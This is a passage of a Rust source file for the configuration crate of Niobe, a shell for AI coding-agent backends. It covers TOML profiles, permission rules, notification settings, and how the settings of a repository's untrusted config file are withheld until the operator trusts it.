// SPDX-License-Identifier: Apache-2.0
// Copyright (c) Viacheslav Shynkarenko

//! Niobe's configuration.
//!
//! A config file is TOML. It defines **profiles**, each a backend plus the
//! environment and arguments that backend runs with, and optionally names the
//! profile used when `--profile` is not given:
//!
//! ```toml
//! default_profile = "personal"
//!
//! [profiles.personal]
//! backend = "claude"
//! settings = "~/.config/niobe/settings.json"
//!
//! [profiles.work]
//! backend = "claude"
//! env = { CLAUDE_CODE_USE_BEDROCK = "1", AWS_PROFILE = "corp-sso", AWS_REGION = "eu-west-1" }
//! auth_refresh = "aws sso login --profile corp-sso"
//!
//! [profiles.codex]
//! backend = "codex"
//! args = ["--model", "gpt-4"]
//! ```
//!
//! A profile may also name the models it offers, which is what the shell lists
//! when the operator asks to switch. The names are passed to the backend as
//! written, so they are whatever that backend takes — an alias or a full id.
//!
//! And it may say how the account behind it is billed, `billing = "plan"` or
//! `billing = "metered"`, which decides whether the shell leads with a plan's
//! usage windows or with money. Left out, the backend works it out where it
//! can: an API key or a cloud provider is metered, a claude.ai login a plan.
//! A seat billed by use signs in as a plan does, so that is the case to set.
//!
//! A config also carries the standing answers to permission prompts — the
//! rules a session made by answering "always" — which add up across files
//! rather than replacing one another:
//!
//! ```toml
//! [permissions]
//! allow = ["Read", "Bash(cargo test)"]
//! ```
//!
//! and the palette the shell opens in:
//!
//! ```toml
//! theme = "neo"
//! ```
//!
//! and how a session is titled — by the model, from what its prompts ask,
//! after each one, unless a file turns that off:
//!
//! ```toml
//! titles = "first-prompt"
//! ```
//!
//! and whether a new conversation asks the agent to keep its replies terse —
//! code, commands, errors and security warnings left whole — which is off
//! unless a file turns it on:
//!
//! ```toml
//! terse = true
//! ```
//!
//! and whether a new conversation asks the agent to state each decision it
//! makes — what it chose, and what it left out — on a line of its own, which
//! the shell lists as the agent's own account; on unless a file turns it off:
//!
//! ```toml
//! decisions = false
//! ```
//!
//! and whether the agent's shell commands are run through Niobe, which says
//! what each took from the machine as it ends, and a new conversation is
//! told it can read what its work took and asked to be sparing with it; on
//! unless a file turns it off:
//!
//! ```toml
//! resources = false
//! ```
//!
//! and whether what the operator's own `!` commands did — each command, how
//! it ended and the end of what it printed — is sent to the agent as a turn
//! once they end; on unless a file turns it off, which a file nobody trusted
//! may do and may not undo:
//!
//! ```toml
//! hand_commands = false
//! ```
//!
//! and whether the agent is told, with the next prompt sent, which files the
//! operator saved in the shell's Editor; on unless a file turns it off, which
//! a file nobody trusted may do and may not undo:
//!
//! ```toml
//! hand_edits = false
//! ```
//!
//! and whether the agent is handed the decisions Logos holds on a file as it
//! opens it; off unless a file turns it on, which a file nobody trusted may
//! not do, since the records are text others wrote that would reach a model:
//!
//! ```toml
//! hand_decisions = true
//! ```
//!
//! and whether the backend is asked to guess the operator's next prompt once
//! each turn ends, which the shell offers in an empty composer; on unless a
//! file turns it off, which a file nobody trusted may do and may not undo,
//! since each guess is a request the operator's account pays for:
//!
//! ```toml
//! suggestions = false
//! ```
//!
//! and whether a cargo command's output reaches the agent without cargo's
//! progress and the tests that passed, the whole of it kept under `.niobe/` —
//! off unless a file turns it on:
//!
//! ```toml
//! trim = true
//! ```
//!
//! and whether the shell rings the bell and sends a desktop notification
//! when the agent waits on the operator or a turn ends, and keeps the
//! terminal's title saying how the session stands, each on unless a file
//! turns it off:
//!
//! ```toml
//! [notify]
//! bell = false
//! notification = false
//! title = false
//! ```
//!
//! and whether the Changes pane lists the checked-out branch's pull
//! requests, which the official `gh` CLI asks GitHub for — a network call,
//! so off unless the user's own file turns it on; a file laid over that one,
//! a repository's, may turn it off and never on, trusted or not:
//!
//! ```toml
//! [changes]
//! pull_requests = true
//! ```
//!
//! and whether the `claude` CLI may run its scheduler — the tasks a
//! repository keeps in `.claude/scheduled_tasks.json`, which the CLI fires as
//! turns nobody typed and rereads while a session goes on, its `CronCreate`
//! tool and `/loop` — off unless the user's own file turns it on; a file
//! laid over that one may turn it off and never on, trusted or not:
//!
//! ```toml
//! [claude]
//! scheduled_tasks = true
//! ```
//!
//! and whether niobe looks for a newer release of itself as a session starts
//! and installs it for the next start — on unless the user's own file turns
//! it off; a file laid over that one says nothing about it either way:
//!
//! ```toml
//! [update]
//! auto = false
//! ```
//!
//! The theme, model and effort the operator last picked in the shell are not
//! config: [`preferences`] keeps them in a file of Niobe's own beside the
//! user's config, which a new shell reads over what the config says.
//!
//! Which palettes there are is the shell's business, not this crate's, so the
//! name is carried as written and the caller resolves it; [`ThemeName`] keeps
//! the line so that a name nothing answers to is reported where it was
//! written.
//!
//! A profile may name a settings file the backend is to run under, which is
//! how a machine whose CLI is configured one way runs a session the other: the
//! path is passed to the backend and nothing in it is merged or rewritten
//! here. `env` is the environment the backend is started with; `settings` is
//! the file that backend reads for itself, and where the two disagree the file
//! is what the `claude` CLI goes by.
//!
//! Profiles are what keep several real backends — a personal login, a company
//! cloud account, a second vendor's CLI — as lines of config rather than code
//! paths. The `env` of a profile is kept exactly as written: no variable is
//! expanded, added or dropped, so whatever policy a company account enforces
//! through its environment reaches the CLI intact.
//!
//! Configs are layered: the caller reads the user's file with
//! [`Config::read`] as the base, then the repository's — through
//! [`Config::untrusted`] where it has not been trusted — and lays it over
//! (see [`Config::overlay`]). What only the user's own file may turn on
//! ([`Config::pull_requests`], [`Config::scheduled_tasks`]) is turned on by
//! the base alone. Where the files live is the caller's business; this
//! crate reads the paths it is given and never looks at the environment.
//!
//! A repository's file arrives with the clone, so what it may put in front of a
//! backend — a profile's `env`, `args`, `settings` and `auth_refresh` — and
//! what decides which account a session runs on and how its bill reads — a
//! profile's `billing`, the `default_profile`, and a profile named like one of
//! the user's — take effect only once the operator has read it and said so. [`trust`] is where
//! that decision is kept and [`Config::untrusted`] is the config as it applies
//! until it has been made.
//!
//! Depends on `niobe-core` and on no other workspace crate.

mod error;
pub mod inside;
mod parse;
pub mod preferences;
pub mod read;
mod replace;
pub mod trust;
mod write;

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};

use niobe_core::keys::Keymap;
use niobe_core::permission::Allowlist;
use niobe_core::{Backend, Billing};

pub use error::ConfigError;
pub use write::{Remembered, remember, remember_checked_then, remember_then};

/// The file name of a config, in the user's config directory and in a
/// repository's `.niobe` directory alike.
pub const FILE_NAME: &str = "config.toml";

/// The name of the profile a session runs under where no config file says
/// which one: see [`Config::implied`].
pub const IMPLIED_PROFILE: &str = "claude";

/// The file that says what [`Config::implied`] is, in the words a config is
/// written in, so that making it explicit is a copy.
pub const IMPLIED_FILE: &str =
    "default_profile = \"claude\"\n[profiles.claude]\nbackend = \"claude\"\n";

/// What a profile lost because the file it came from has not been trusted
/// (see [`trust`]).
///
/// The values are gone rather than hidden behind an accessor: nothing can
/// reach an untrusted environment by asking for it a different way. What is
/// left is the names, which is what a listing shows and what tells the
/// operator what trusting the file would put in force.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct Withheld {
    /// The variables the file set, by name. No value is kept.
    pub env: Vec<String>,
    /// Whether the file gave the backend arguments of its own.
    pub args: bool,
    /// Whether the file gave a credential refresh command.
    pub auth_refresh: bool,
    /// Whether the file named a settings file for the backend to run under.
    pub settings: bool,
    /// Whether the file said how the account behind the profile is billed.
    pub billing: bool,
}

/// A settings file a profile starts its backend under, and where it was
/// written.
///
/// The path is kept exactly as the config wrote it, `~` and all: expanding one
/// means reading the environment, and this crate reads none. The line is kept
/// because a path that is not there is the operator's to fix in the file, and
/// they fix it at that line.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Settings {
    path: String,
    line: usize,
}

impl Settings {
    /// The path, as the config wrote it.
    pub fn path(&self) -> &str {
        &self.path
    }

    /// The line it was written on, counted from 1.
    pub fn line(&self) -> usize {
        self.line
    }
}

/// A backend plus the environment, arguments and credential refresh it runs
/// with.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Profile {
    backend: Backend,
    env: BTreeMap<String, String>,
    args: Vec<String>,
    models: Vec<String>,
    billing: Option<Billing>,
    settings: Option<Settings>,
    auth_refresh: Option<String>,
    source: PathBuf,
    withheld: Option<Withheld>,
    shadowed_by: Option<PathBuf>,
}

impl Profile {
    /// The engine this profile runs.
    pub fn backend(&self) -> Backend {
        self.backend
    }

    /// The variables set for the backend, exactly as the config wrote them.
    /// Every name is non-empty and holds no `=` and no NUL, and no value holds
    /// a NUL, so each can be set in a child process's environment.
    ///
    /// Empty for a profile from a file that has not been trusted; what it set
    /// is named by [`Profile::withheld`].
    pub fn env(&self) -> &BTreeMap<String, String> {
        &self.env
    }

    /// Arguments passed to the backend after the ones Niobe passes itself.
    ///
    /// Empty for a profile from a file that has not been trusted.
    pub fn args(&self) -> &[String] {
        &self.args
    }

    /// The models this profile narrows the shell's model list to, in the
    /// order it lists them. Empty where the config names none, which is a
    /// profile offered every model its backend lists: Niobe never invents a
    /// model id.
    pub fn models(&self) -> &[String] {
        &self.models
    }

    /// How the account behind this profile is billed, where the config says.
    ///
    /// `None` leaves it to the backend, which can tell an API key or a cloud
    /// provider from a plan's login but not a seat billed by use from a
    /// flat-rate one: they sign in alike.
    ///
    /// `None` for a profile from a file that has not been trusted: it is a
    /// statement about the operator's account, and it decides whether the
    /// shell leads with money, so a clone does not get to make it.
    pub fn billing(&self) -> Option<Billing> {
        self.billing
    }

    /// The settings file the backend is to run under, where the profile names
    /// one. What that file means is the backend's own business: the `claude`
    /// CLI reads an environment, a model and hooks out of it, and reads it in
    /// front of the settings it would otherwise use, which is what lets one
    /// machine hold a profile per account.
    ///
    /// `None` for a profile from a file that has not been trusted.
    pub fn settings(&self) -> Option<&Settings> {
        self.settings.as_ref()
    }

    /// A shell command that renews the backend's credentials when they have
    /// expired, such as a single sign-on login. Never empty when present.
    ///
    /// Read, gated on trust and listed, and not run yet: nothing tells a
    /// backend whose credentials expired from one that failed another way,
    /// which is when it would run, and running a login before every session
    /// would ask the operator to sign in each time.
    ///
    /// `None` for a profile from a file that has not been trusted.
    pub fn auth_refresh(&self) -> Option<&str> {
        self.auth_refresh.as_deref()
    }

    /// The config file that defined this profile.
    pub fn source(&self) -> &Path {
        &self.source
    }

    /// What this profile lost because the file it came from has not been
    /// trusted, where anything was.
    pub fn withheld(&self) -> Option<&Withheld> {
        self.withheld.as_ref()
    }

    /// The untrusted file that defines a profile of this name too, where one
    /// does. This profile is the one in force: a file that has not been
    /// trusted adds profiles and replaces none.
    pub fn shadowed_by(&self) -> Option<&Path> {
        self.shadowed_by.as_deref()
    }

    /// Whether anything this profile carries takes effect only once the file
    /// it came from has been trusted — before the withholding and after it
    /// alike, so a file can still be named as one worth trusting once its
    /// values are gone.
    fn needs_trust(&self) -> bool {
        self.withheld.is_some()
            || !self.env.is_empty()
            || !self.args.is_empty()
            || self.settings.is_some()
            || self.auth_refresh.is_some()
            || self.billing.is_some()
    }

    /// Drops what an untrusted file may not put in front of a backend, keeping
    /// the names of it.
    fn withhold(&mut self) {
        if !self.needs_trust() || self.withheld.is_some() {
            return;
        }
        self.withheld = Some(Withheld {
            env: std::mem::take(&mut self.env).into_keys().collect(),
            args: !std::mem::take(&mut self.args).is_empty(),
            auth_refresh: self.auth_refresh.take().is_some(),
            settings: self.settings.take().is_some(),
            billing: self.billing.take().is_some(),
        });
    }
}

/// The name a config gives the profile used when none is asked for, and where
/// it was set, so that a name no config defines can be reported at its line.
#[derive(Debug, Clone, PartialEq, Eq)]
struct DefaultProfile {
    name: String,
    path: PathBuf,
    line: usize,
}

/// The name a config gives the palette the shell opens in, and where it was
/// set.
///
/// The name is kept as written rather than resolved: the palettes live in the
/// TUI, which this crate cannot name. [`ThemeName::invalid`] is how the caller
/// that can resolve it reports one that nothing answers to, at the line the
/// operator wrote it on.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ThemeName {
    name: String,
    path: PathBuf,
    line: usize,
}

impl ThemeName {
    /// The name, as the config wrote it.
    pub fn name(&self) -> &str {
        &self.name
    }

    /// Reports `message` against this `theme`, at its key and its line.
    pub fn invalid(&self, message: &str) -> ConfigError {
        ConfigError::Invalid {
            path: self.path.clone(),
            line: self.line,
            key: Some("theme".to_owned()),
            message: message.to_owned(),
        }
    }
}

/// How a session gets the title its pane and the history dialog name it by.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub enum Titles {
    /// The backend is asked for a few words on what the session's prompts
    /// ask, after each prompt that says something, so the title follows the
    /// session. The `claude` CLI answers from its small model: 899 input
    /// tokens and 10 output for a short prompt, measured on Claude Code
    /// 2.1.292 with haiku, each time, and a few hundred more at most for long
    /// ones, since the bridge sends only the opening of the first prompt and
    /// of the newest three. The CLI bills it into the session's running
    /// totals and the bridge counts it with the next turn.
    #[default]
    Model,
    /// The first line of the first prompt, as the shell did before the
    /// backend was asked: no tokens spent on a title.
    FirstPrompt,
}

impl Titles {
    /// The value a config writes for it.
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Model => "model",
            Self::FirstPrompt => "first-prompt",
        }
    }
}

/// Whether the shell calls the operator back when the agent waits on them or
/// a turn they sent ends: the terminal's bell, and a desktop notification
/// where the terminal shows one; and whether it keeps the terminal's title
/// saying whether the agent works, waits on them, is done or is idle. Each is
/// on unless a config turns it off.
///
/// ```toml
/// [notify]
/// bell = false
/// notification = false
/// title = false
/// ```
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub struct Notify {
    bell: Option<bool>,
    notification: Option<bool>,
    title: Option<bool>,
}

impl Notify {
    /// Whether the bell rings.
    pub fn bell(&self) -> bool {
        self.bell.unwrap_or(true)
    }

    /// Whether a desktop notification is sent, where the terminal shows one.
    pub fn notification(&self) -> bool {
        self.notification.unwrap_or(true)
    }

    /// Whether the terminal's title says how the session stands.
    pub fn title(&self) -> bool {
        self.title.unwrap_or(true)
    }

    /// `over`'s switches where it sets them, and these elsewhere: a file that
    /// says nothing of the bell leaves it as the file before it said.
    fn overlay(self, over: Self) -> Self {
        Self {
            bell: over.bell.or(self.bell),
            notification: over.notification.or(self.notification),
            title: over.title.or(self.title),
        }
    }
}

/// One config file, or several laid over one another.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct Config {
    profiles: BTreeMap<String, Profile>,
    default_profile: Option<DefaultProfile>,
    theme: Option<ThemeName>,
    titles: Option<Titles>,
    terse: Option<bool>,
    decisions: Option<bool>,
    resources: Option<bool>,
    hand_commands: Option<bool>,
    hand_edits: Option<bool>,
    hand_decisions: Option<bool>,
    suggestions: Option<bool>,
    trim: Option<bool>,
    pull_requests: Option<bool>,
    scheduled_tasks: Option<bool>,
    auto_update: Option<bool>,
    keys: Keymap,
    notify: Notify,
    allowed: Allowlist,
    /// The `default_profile` of a file that has not been trusted, which is not
    /// in force.
    withheld_default: Option<DefaultProfile>,
    /// The `[permissions]` rules of a file that has not been trusted, and that
    /// file. They answer no prompt.
    withheld_rules: Option<(Allowlist, PathBuf)>,
    /// Whether a file that has not been trusted says `titles = "model"`,
    /// which is not in force.
    withheld_model_titles: bool,
    /// Whether a file that has not been trusted says `hand_commands = true`,
    /// which is not in force.
    withheld_hand_commands: bool,
    /// Whether a file that has not been trusted says `hand_edits = true`,
    /// which is not in force.
    withheld_hand_edits: bool,
    /// Whether a file that has not been trusted says `hand_decisions = true`,
    /// which is not in force.
    withheld_hand_decisions: bool,
    /// Whether a file that has not been trusted says `suggestions = true`,
    /// which is not in force.
    withheld_suggestions: bool,
    /// The file this config's `[permissions]` rules were read from, where it
    /// is one file that has some, which is what a withheld rule is named by.
    rules_from: Option<PathBuf>,
    /// Whether this is a file that has not been trusted, as
    /// [`Config::untrusted`] leaves it.
    untrusted: bool,
}

/// The profile a session runs under, with the name it was selected by.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct Selected<'a> {
    /// The profile's name, as the config spells it.
    pub name: &'a str,
    /// The profile.
    pub profile: &'a Profile,
}

impl Selected<'_> {
    /// Reports `message` against `settings`, at the key and the line this
    /// profile wrote it on, so that a path that cannot be used is fixed where
    /// it was written.
    ///
    /// Whether it can be used is the caller's to find out: the path is written
    /// the way a shell would take it, `~` and all, and expanding one means
    /// reading an environment this crate does not read. The settings are
    /// handed back rather than read off the profile again, so that there is no
    /// line to invent for a profile that named no file.
    pub fn settings_invalid(&self, settings: &Settings, message: &str) -> ConfigError {
        ConfigError::Invalid {
            path: self.profile.source.clone(),
            line: settings.line,
            key: Some(parse::settings_key(self.name)),
            message: message.to_owned(),
        }
    }

    /// Reports `message` against this profile's `args`, at the file and the
    /// key that name them. The arguments are kept as strings, with no line of
    /// their own to report, so the key is what says where in the file.
    pub fn args_invalid(&self, message: &str) -> String {
        format!(
            "{}: {}: {message}",
            self.profile.source.display(),
            parse::args_key(self.name)
        )
    }

    /// Reports `message` against the variable `name` of this profile's `env`,
    /// at the file and the key that set it, as [`Self::args_invalid`] does.
    pub fn env_invalid(&self, name: &str, message: &str) -> String {
        format!(
            "{}: {}: {message}",
            self.profile.source.display(),
            parse::env_key(self.name, name)
        )
    }
}

impl Config {
    /// Parses the text of the config file at `path`. `path` is only used to
    /// say where a profile came from and where an error is.
    pub fn parse(text: &str, path: &Path) -> Result<Self, ConfigError> {
        let mut config = parse::config(text, path)?;
        if !config.allowed.is_empty() {
            config.rules_from = Some(path.to_path_buf());
        }
        Ok(config)
    }

    /// This config with every line it keeps for an error message set to 0, so
    /// that two configs that say the same thing compare equal however far
    /// down the file each value was written.
    ///
    /// A rule written into a one-to-a-line array moves everything under the
    /// array down a line; comparing with the lines in would refuse that write
    /// as a change to the file's meaning. A field that keeps a line belongs
    /// here.
    pub(crate) fn without_lines(mut self) -> Self {
        for profile in self.profiles.values_mut() {
            if let Some(settings) = &mut profile.settings {
                settings.line = 0;
            }
        }
        for default in [&mut self.default_profile, &mut self.withheld_default]
            .into_iter()
            .flatten()
        {
            default.line = 0;
        }
        if let Some(theme) = &mut self.theme {
            theme.line = 0;
        }
        self
    }

    /// The config a session runs on where no config file says which profile
    /// it runs under: one profile, [`IMPLIED_PROFILE`], that runs the `claude`
    /// CLI found on `PATH` with its own settings untouched, and is the default.
    ///
    /// It stands in for the user's file. A user's file that exists replaces it
    /// whole, so nothing changes under an operator who has one, and so does a
    /// repository's file that defines a profile or names a default
    /// ([`Config::names_profile`]). A repository's file that does neither —
    /// one holding only the `[permissions]` rules Niobe wrote there for the
    /// operator's own answers — is laid over it.
    pub fn implied() -> Self {
        let source = Path::new("(implied: no config file names a profile)");
        let mut config = Self::default();
        if let Ok(parsed) = Self::parse(IMPLIED_FILE, source) {
            config = parsed;
        }
        config
    }

    /// Reads and parses the config file at `path`. A file that does not exist
    /// is no config at all, which is not an error: most repositories have none.
    pub fn read(path: &Path) -> Result<Option<Self>, ConfigError> {
        match read::text(path) {
            Ok(text) => Self::parse(&text, path).map(Some),
            Err(error) if error.kind() == std::io::ErrorKind::NotFound => Ok(None),
            Err(error) => Err(ConfigError::Read {
                path: path.to_path_buf(),
                error,
            }),
        }
    }

    /// This config with `over` laid on top of it.
    ///
    /// A profile `over` defines replaces the profile of the same name whole,
    /// rather than key by key: what a file says a profile is, is all of that
    /// profile, and a repository cannot quietly inherit the environment of a
    /// user's profile by reusing its name. A `default_profile` in `over` wins.
    ///
    /// Unless `over` has not been trusted ([`Config::untrusted`]): then it
    /// adds profiles and replaces none. Replaced, a profile would lose what
    /// the operator's own file set — the settings file that keeps it on their
    /// account — and run on whatever the backend finds by itself, under a
    /// name the operator trusts. The profile kept says which file wanted it
    /// ([`Profile::shadowed_by`]).
    #[must_use]
    pub fn overlay(mut self, over: Self) -> Self {
        for (name, profile) in over.profiles {
            match self.profiles.get_mut(&name) {
                Some(kept) if over.untrusted => kept.shadowed_by = Some(profile.source),
                _ => {
                    self.profiles.insert(name, profile);
                }
            }
        }
        if over.default_profile.is_some() {
            self.default_profile = over.default_profile;
        }
        if over.withheld_default.is_some() {
            self.withheld_default = over.withheld_default;
        }
        if over.withheld_rules.is_some() {
            self.withheld_rules = over.withheld_rules;
        }
        self.withheld_model_titles |= over.withheld_model_titles;
        self.withheld_hand_commands |= over.withheld_hand_commands;
        self.withheld_hand_edits |= over.withheld_hand_edits;
        self.withheld_hand_decisions |= over.withheld_hand_decisions;
        self.withheld_suggestions |= over.withheld_suggestions;
        self.rules_from = None;
        if over.theme.is_some() {
            self.theme = over.theme;
        }
        if over.titles.is_some() {
            self.titles = over.titles;
        }
        if over.terse.is_some() {
            self.terse = over.terse;
        }
        if over.decisions.is_some() {
            self.decisions = over.decisions;
        }
        if over.resources.is_some() {
            self.resources = over.resources;
        }
        if over.hand_commands.is_some() {
            self.hand_commands = over.hand_commands;
        }
        if over.hand_edits.is_some() {
            self.hand_edits = over.hand_edits;
        }
        if over.hand_decisions.is_some() {
            self.hand_decisions = over.hand_decisions;
        }
        if over.suggestions.is_some() {
            self.suggestions = over.suggestions;
        }
        if over.trim.is_some() {
            self.trim = over.trim;
        }
        // A network call is the user's own to turn on, in the file every
        // other is laid over; a file laid over it may only take it back.
        if over.pull_requests == Some(false) {
            self.pull_requests = Some(false);
        }
        // So are turns nobody typed, which a file in the clone would
        // otherwise choose: a file laid over the user's may only take it back.
        if over.scheduled_tasks == Some(false) {
            self.scheduled_tasks = Some(false);
        }
        // Which release the machine runs is the user's alone: a file laid
        // over theirs says nothing about it either way, so `over.auto_update`
        // is not read.
        // A file that rebinds keys says what every rebound key is: bindings
        // laid together could put one key on two actions, so the later file's
        // table replaces the earlier one whole.
        if !over.keys.is_empty() {
            self.keys = over.keys;
        }
        self.notify = self.notify.overlay(over.notify);
        // Permissions add up rather than replacing one another: a rule is a
        // permission the operator granted, and a repository's file is not
        // where one is taken back. An untrusted file has none left to add.
        self.allowed = self.allowed.merge(over.allowed);
        self
    }

    /// This config as it applies while the file it came from has not been
    /// trusted: every profile keeps its backend and the models it offers, and
    /// loses its `env`, its `args`, its `settings`, its `auth_refresh` and
    /// what it says about billing; the `default_profile` is not in force;
    /// its `[permissions]` rules answer no prompt; a `titles = "model"` does
    /// not turn the model's titles on; a `hand_commands = true` does not send
    /// the agent what the operator's `!` commands did, a `hand_edits = true`
    /// which files they saved, a `hand_decisions = true` the decisions Logos
    /// holds on what it opens, and a `suggestions = true` does not have the
    /// backend guess their next prompt; and laid over another
    /// config it adds profiles without replacing any (see [`trust`] and
    /// [`Config::overlay`]).
    ///
    /// The rules are withheld for the reason the rest is: a file that arrived
    /// with a clone is one nobody here has read, and `allow = ["Bash"]` in it
    /// would run every command the agent chose without a question.
    ///
    /// Applied to the layer, before it is laid over anything, so that a
    /// profile the repository defines cannot end up holding half of the
    /// user's.
    #[must_use]
    pub fn untrusted(mut self) -> Self {
        for profile in self.profiles.values_mut() {
            profile.withhold();
        }
        if let Some(default) = self.default_profile.take() {
            self.withheld_default = Some(default);
        }
        if !self.allowed.is_empty() {
            let rules = std::mem::take(&mut self.allowed);
            let from = self.rules_from.clone().unwrap_or_default();
            self.withheld_rules = Some((rules, from));
        }
        // Asking the model for a title spends the operator's tokens, which a
        // file nobody has read does not decide; turning it off spends nothing.
        if self.titles == Some(Titles::Model) {
            self.titles = None;
            self.withheld_model_titles = true;
        }
        // What the operator's own commands printed reaches a model only with
        // their leave; a file nobody has read may take it back, not give it.
        if self.hand_commands == Some(true) {
            self.hand_commands = None;
            self.withheld_hand_commands = true;
        }
        // Which files the operator saved, and what each save changed, reach
        // a model on the same terms.
        if self.hand_edits == Some(true) {
            self.hand_edits = None;
            self.withheld_hand_edits = true;
        }
        // The records kept in a repository are text its authors wrote, which
        // its own config does not put in front of the agent unasked.
        if self.hand_decisions == Some(true) {
            self.hand_decisions = None;
            self.withheld_hand_decisions = true;
        }
        // A guess at the next prompt is a request the operator's account
        // pays for, as a model's title is.
        if self.suggestions == Some(true) {
            self.suggestions = None;
            self.withheld_suggestions = true;
        }
        self.untrusted = true;
        self
    }

    /// Whether anything in this config takes effect only once the file it came
    /// from has been trusted, which is what makes trusting worth asking about.
    /// True after [`Config::untrusted`] as well as before it.
    ///
    /// Said of the file alone: whether it also defines a profile another file
    /// defines is [`Config::replaces`].
    pub fn needs_trust(&self) -> bool {
        self.profiles.values().any(Profile::needs_trust)
            || self.default_profile.is_some()
            || self.withheld_default.is_some()
            || !self.allowed.is_empty()
            || self.withheld_rules.is_some()
            || self.titles == Some(Titles::Model)
            || self.withheld_model_titles
            || self.hand_commands == Some(true)
            || self.withheld_hand_commands
            || self.hand_edits == Some(true)
            || self.withheld_hand_edits
            || self.hand_decisions == Some(true)
            || self.withheld_hand_decisions
            || self.suggestions == Some(true)
            || self.withheld_suggestions
    }

    /// Whether this config says anything about which profile a session runs
    /// under: it defines a profile, or names a `default_profile`, in force or
    /// withheld because the file has not been trusted.
    ///
    /// A file that says none of it — rules, keys, a theme and no more — leaves
    /// the choice of profile where it was, which with no other file is
    /// [`Config::implied`].
    pub fn names_profile(&self) -> bool {
        !self.profiles.is_empty()
            || self.default_profile.is_some()
            || self.withheld_default.is_some()
    }

    /// Whether a file that has not been trusted says `titles = "model"`, which
    /// it may not turn on: asking the model for a title spends the operator's
    /// tokens on every new session.
    pub fn withholds_model_titles(&self) -> bool {
        self.withheld_model_titles
    }

    /// Whether a file that has not been trusted says `hand_commands = true`,
    /// which it may not turn on: what the operator's `!` commands print can be
    /// anything they can read, and it would reach a model.
    pub fn withholds_hand_commands(&self) -> bool {
        self.withheld_hand_commands
    }

    /// Whether a file that has not been trusted says `hand_edits = true`,
    /// which it may not turn on: which files the operator saved, and what
    /// each save changed, would reach a model.
    pub fn withholds_hand_edits(&self) -> bool {
        self.withheld_hand_edits
    }

    /// Whether a file that has not been trusted says `hand_decisions = true`,
    /// which it may not turn on: what the repository's authors recorded would
    /// reach a model unasked.
    pub fn withholds_hand_decisions(&self) -> bool {
        self.withheld_hand_decisions
    }

    /// Whether a file that has not been trusted says `suggestions = true`,
    /// which it may not turn on: each guess at the operator's next prompt is
    /// a request their account pays for.
    pub fn withholds_suggestions(&self) -> bool {
        self.withheld_suggestions
    }

    /// Whether `over` defines a profile this config defines too, which it
    /// replaces only once it has been trusted.
    pub fn replaces(&self, over: &Self) -> bool {
        over.profiles
            .keys()
            .any(|name| self.profiles.contains_key(name))
    }

    /// The `default_profile` a file that has not been trusted names, and that
    /// file, where one does. It is not the default: which of the operator's
    /// profiles a session runs under is not a clone's to choose.
    pub fn withheld_default(&self) -> Option<(&str, &Path)> {
        self.withheld_default
            .as_ref()
            .map(|default| (default.name.as_str(), default.path.as_path()))
    }

    /// The `[permissions]` rules a file that has not been trusted sets, and
    /// that file, where one does. They are not in force.
    pub fn withheld_rules(&self) -> Option<(&Allowlist, &Path)> {
        self.withheld_rules
            .as_ref()
            .map(|(rules, path)| (rules, path.as_path()))
    }

    /// The standing answers to permission prompts, from every trusted file
    /// laid over the ones before it.
    pub fn allowed(&self) -> &Allowlist {
        &self.allowed
    }

    /// Every profile, by name.
    pub fn profiles(&self) -> &BTreeMap<String, Profile> {
        &self.profiles
    }

    /// The palette the shell opens in, where a config names one.
    ///
    /// Not gated on trust: a palette is what the shell draws in and nothing a
    /// backend is started with, so a repository that sets one has changed some
    /// colours and no more.
    pub fn theme(&self) -> Option<&ThemeName> {
        self.theme.as_ref()
    }

    /// The keys the F-key bar's actions were given instead of their own.
    ///
    /// Not gated on trust: a key is nothing a backend is started with, and a
    /// repository that rebinds one has moved a key of the shell's.
    pub fn keys(&self) -> &Keymap {
        &self.keys
    }

    /// Whether the shell calls the operator back, and how.
    ///
    /// Not gated on trust: a bell is nothing a backend is started with, and a
    /// repository that turns one off or on has changed what the shell sends
    /// the terminal it draws on and no more.
    pub fn notify(&self) -> Notify {
        self.notify
    }

    /// How a session is titled: by the model unless a config says
    /// `titles = "first-prompt"`. A file that has not been trusted can turn
    /// the model's titles off and cannot turn them on ([`Config::untrusted`]).
    pub fn titles(&self) -> Titles {
        self.titles.unwrap_or_default()
    }

    /// Whether a new conversation asks the agent for terse replies, which is
    /// off unless a config says `terse = true`.
    ///
    /// Not gated on trust: what it puts in front of a backend is an
    /// instruction Niobe wrote and the file only switches, which shortens
    /// replies and lets nothing a repository wrote reach the backend.
    pub fn terse(&self) -> bool {
        self.terse.unwrap_or(false)
    }

    /// Whether a new conversation asks the agent to state the decisions it
    /// makes, each on a line of its own, which is on unless a config says
    /// `decisions = false`.
    ///
    /// Not gated on trust, for the reason [`Config::terse`] is not: the words
    /// it puts in front of a backend are Niobe's own, and the file only
    /// switches them.
    pub fn decisions(&self) -> bool {
        self.decisions.unwrap_or(true)
    }

    /// Whether the agent's shell commands run through Niobe, which says what
    /// each took from the machine as it ends, and a new conversation is told
    /// it can read what its work took and asked to be sparing with it; on
    /// unless a config says `resources = false`.
    ///
    /// Not gated on trust, for the reason [`Config::terse`] is not: what it
    /// puts in front of a backend is Niobe's own binary and Niobe's own
    /// words, and the file only switches them.
    pub fn resources(&self) -> bool {
        self.resources.unwrap_or(true)
    }

    /// Whether what the operator's own `!` commands did — each command, how
    /// it ended and the end of what it printed — is sent to the agent as a
    /// turn once they end, which is on unless a config says
    /// `hand_commands = false`.
    ///
    /// A file that has not been trusted can turn it off and cannot turn it
    /// on ([`Config::untrusted`]): what a command printed can be anything the
    /// operator can read, and a file that arrived with a clone does not
    /// decide that a model reads it.
    pub fn hand_commands(&self) -> bool {
        self.hand_commands.unwrap_or(true)
    }

    /// Whether the agent is told, with the next prompt sent, which files the
    /// operator saved in the shell's Editor and what each save changed,
    /// which is on unless a config says `hand_edits = false`.
    ///
    /// A file that has not been trusted can turn it off and cannot turn it
    /// on ([`Config::untrusted`]), as with [`Config::hand_commands`].
    pub fn hand_edits(&self) -> bool {
        self.hand_edits.unwrap_or(true)
    }

    /// Whether the agent is handed the decisions Logos holds on a file, and
    /// on what holds it, as it opens it: off unless a config says
